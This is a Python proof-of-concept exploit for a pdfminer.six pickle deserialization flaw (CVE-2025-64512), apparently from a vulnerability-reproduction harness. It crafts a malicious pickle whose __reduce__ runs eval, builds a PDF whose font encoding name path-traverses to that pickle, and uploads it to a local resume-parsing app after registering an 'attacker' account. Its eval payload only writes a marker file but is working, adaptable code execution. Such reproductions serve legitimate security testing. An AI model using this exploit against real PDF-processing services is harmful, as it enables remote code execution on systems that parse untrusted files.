#!/usr/bin/env python3
"""CVE-2025-64512 – pdfminer.six pickle deserialization via crafted PDF.

The vulnerable CMapDB._load_data() resolves a CMap name from the PDF into
a path like  <dir>/<name>.pickle.gz  and then pickle.loads() the content.
A malicious PDF can reference a CMap whose name contains path-traversal
components (e.g. "../../../tmp/evil") so that _load_data opens an attacker-
controlled .pickle.gz file and deserialises it.

Plan
----
1. Create a malicious gzipped pickle that, when deserialised, writes a
   file into /tmp/vexds_watch/.
2. Place that pickle at a known filesystem path (outside the watched dir).
3. Build a minimal PDF whose CMap reference resolves to that pickle path.
4. Upload the PDF to the app's POST /predict endpoint.
5. pdfplumber → pdfminer → CMapDB._load_data → pickle.loads → file created.
"""
import gzip
import io
import os
import pickle
import struct
import sys
import time
import urllib.request
import urllib.parse
import http.cookiejar
import uuid
import tempfile

BENIGN = "--benign" in sys.argv

BASE = "http://127.0.0.1:8000"

# ---------------------------------------------------------------------------
# Helper: wait for the server to be up
# ---------------------------------------------------------------------------
def wait_for_server(url, retries=30, delay=0.5):
    for _ in range(retries):
        try:
            urllib.request.urlopen(url, timeout=2)
            return
        except Exception:
            time.sleep(delay)
    raise RuntimeError("Server not reachable")

# ---------------------------------------------------------------------------
# Helper: multipart form-data builder
# ---------------------------------------------------------------------------
def build_multipart(fields, files):
    boundary = uuid.uuid4().hex
    body = b""
    for key, value in fields.items():
        body += f"--{boundary}\r\n".encode()
        body += f"Content-Disposition: form-data; name=\"{key}\"\r\n\r\n".encode()
        body += value.encode() + b"\r\n"
    for key, (filename, data, content_type) in files.items():
        body += f"--{boundary}\r\n".encode()
        body += f"Content-Disposition: form-data; name=\"{key}\"; filename=\"{filename}\"\r\n".encode()
        body += f"Content-Type: {content_type}\r\n\r\n".encode()
        body += data + b"\r\n"
    body += f"--{boundary}--\r\n".encode()
    content_type = f"multipart/form-data; boundary={boundary}"
    return body, content_type

# ---------------------------------------------------------------------------
# Step 0: Create the malicious pickle file on disk
# ---------------------------------------------------------------------------

# We place the pickle at /tmp/pwned.pickle.gz
# The CMap name in the PDF will path-traverse to reach it.

PICKLE_PATH = "/tmp/pwned.pickle.gz"
WATCH_DIR = "/tmp/vexds_watch"
MARKER_FILE = os.path.join(WATCH_DIR, "exploited")

class _Exploit:
    def __reduce__(self):
        # When unpickled, this creates a file in /tmp/vexds_watch/
        return (eval, ("__import__('builtins').open('/tmp/vexds_watch/exploited','w').write('pwned')",))

if not BENIGN:
    payload = pickle.dumps({"__module__": "exploit", "__reduce__": None})
    # Actually we need the pickle to execute code.  pickle.loads returns the
    # result, but _load_data wraps it in type().  We just need the side effect.
    payload = pickle.dumps(_Exploit())
    with gzip.open(PICKLE_PATH, "wb") as f:
        f.write(payload)

# ---------------------------------------------------------------------------
# Minimal PDF builder
# ---------------------------------------------------------------------------

def _obj(num, content):
    """Wrap *content* (bytes) as an indirect PDF object."""
    return f"{num} 0 obj\n".encode() + content + b"\nendobj\n"

def _dict(d):
    parts = [b"<<"]
    for k, v in d.items():
        parts.append(f" /{k} {v}".encode())
    parts.append(b" >>")
    return b"".join(parts)

def _stream(d, data):
    d["Length"] = str(len(data))
    return _dict(d) + b"\nstream\n" + data + b"\nendstream"

def build_benign_pdf():
    """A trivial valid PDF with one page that has some text."""
    # Minimal PDF with a simple page
    objects = []
    # 1: Catalog
    objects.append((1, b"<< /Type /Catalog /Pages 2 0 R >>"))
    # 2: Pages
    objects.append((2, b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>"))
    # 3: Page
    objects.append((3, b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>"))
    # 4: Content stream
    stream_data = b"BT /F1 12 Tf 100 700 Td (Hello World) Tj ET"
    objects.append((4, _stream({}, stream_data)))
    # 5: Font
    objects.append((5, b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>"))

    pdf = b"%PDF-1.4\n"
    offsets = {}
    for num, content in objects:
        offsets[num] = len(pdf)
        pdf += _obj(num, content)

    xref_offset = len(pdf)
    pdf += b"xref\n"
    pdf += f"0 {len(objects)+1}\n".encode()
    pdf += b"0000000000 65535 f \n"
    for num in range(1, len(objects)+1):
        pdf += f"{offsets[num]:010d} 00000 n \n".encode()
    pdf += b"trailer\n"
    pdf += f"<< /Size {len(objects)+1} /Root 1 0 R >>\n".encode()
    pdf += b"startxref\n"
    pdf += f"{xref_offset}\n".encode()
    pdf += b"%%EOF\n"
    return pdf

def build_malicious_pdf():
    """Build a PDF that triggers CMapDB._load_data with a traversal name.

    The key idea: we define a Font that uses a CMap as its Encoding.
    pdfminer resolves the CMap name via CMapDB.get_cmap(name), which calls
    _load_data(name).  The name is used to build:
        <cmap_dir>/<name>.pickle.gz
    By setting name to a relative path that traverses out of the cmap
    directory to /tmp/pwned, _load_data opens /tmp/pwned.pickle.gz.

    The pdfminer cmap directory is something like:
        /usr/lib/python3/dist-packages/pdfminer/cmap/
    or wherever pdfminer is installed.  We need to figure out how many
    "../" to prepend.  We'll use enough to definitely reach /.
    The name becomes: ../../../../../../../../tmp/pwned
    Which resolves to: <cmap_dir>/../../../../../../../../tmp/pwned.pickle.gz
    = /tmp/pwned.pickle.gz
    """
    # The traversal name for the CMap
    traversal = "../../../../../../../../tmp/pwned"

    objects = []
    # 1: Catalog
    objects.append((1, b"<< /Type /Catalog /Pages 2 0 R >>"))
    # 2: Pages
    objects.append((2, b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>"))
    # 3: Page — references font F1 and has a content stream that uses it
    objects.append((3, b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>"))
    # 4: Content stream — use the font to trigger CMap loading
    stream_data = b"BT /F1 12 Tf 100 700 Td <0041> Tj ET"
    objects.append((4, _stream({}, stream_data)))
    # 5: Font with CMap encoding (the traversal name)
    # Using /Type0 font with /Encoding set to the CMap name triggers CMapDB lookup
    font_obj = (
        b"<< /Type /Font /Subtype /Type0 /BaseFont /Malicious "
        b"/Encoding /" + traversal.encode() + b" "
        b"/DescendantFonts [6 0 R] >>"
    )
    objects.append((5, font_obj))
    # 6: CIDFont descendant (minimal)
    objects.append((6, b"<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Malicious /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>"))

    pdf = b"%PDF-1.4\n"
    offsets = {}
    for num, content in objects:
        offsets[num] = len(pdf)
        pdf += _obj(num, content)

    xref_offset = len(pdf)
    pdf += b"xref\n"
    pdf += f"0 {len(objects)+1}\n".encode()
    pdf += b"0000000000 65535 f \n"
    for num in range(1, len(objects)+1):
        pdf += f"{offsets[num]:010d} 00000 n \n".encode()
    pdf += b"trailer\n"
    pdf += f"<< /Size {len(objects)+1} /Root 1 0 R >>\n".encode()
    pdf += b"startxref\n"
    pdf += f"{xref_offset}\n".encode()
    pdf += b"%%EOF\n"
    return pdf

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    wait_for_server(BASE + "/")

    # We need a cookie jar to maintain session (login_required)
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPRedirectHandler(),
    )

    # 1. Register a user
    reg_data = urllib.parse.urlencode({
        "username": "attacker",
        "email": "attacker@example.com",
        "password": "password123",
    }).encode()
    try:
        opener.open(urllib.request.Request(
            BASE + "/register", data=reg_data, method="POST"
        ), timeout=5)
    except Exception:
        pass  # may redirect, that's fine

    # 2. Login
    login_data = urllib.parse.urlencode({
        "email": "attacker@example.com",
        "password": "password123",
    }).encode()
    try:
        opener.open(urllib.request.Request(
            BASE + "/login", data=login_data, method="POST"
        ), timeout=5)
    except Exception:
        pass

    # 3. Build PDF
    if BENIGN:
        pdf_data = build_benign_pdf()
    else:
        pdf_data = build_malicious_pdf()

    # 4. Upload
    body, ct = build_multipart({}, {
        "resume": ("resume.pdf", pdf_data, "application/pdf"),
    })
    req = urllib.request.Request(
        BASE + "/predict",
        data=body,
        headers={"Content-Type": ct},
        method="POST",
    )
    try:
        resp = opener.open(req, timeout=10)
        status = resp.status
        resp_body = resp.read().decode("utf-8", errors="replace")[:500]
    except urllib.error.HTTPError as e:
        status = e.code
        resp_body = e.read().decode("utf-8", errors="replace")[:500]
    except Exception as e:
        status = 0
        resp_body = str(e)

    if BENIGN:
        print(f"{status} {resp_body}")
    else:
        # Check success
        if os.path.exists(MARKER_FILE):
            print("Exploit succeeded: marker file created.")
        else:
            print(f"Server responded {status}. Marker file not yet found.")
            print(resp_body[:300])

if __name__ == "__main__":
    main()
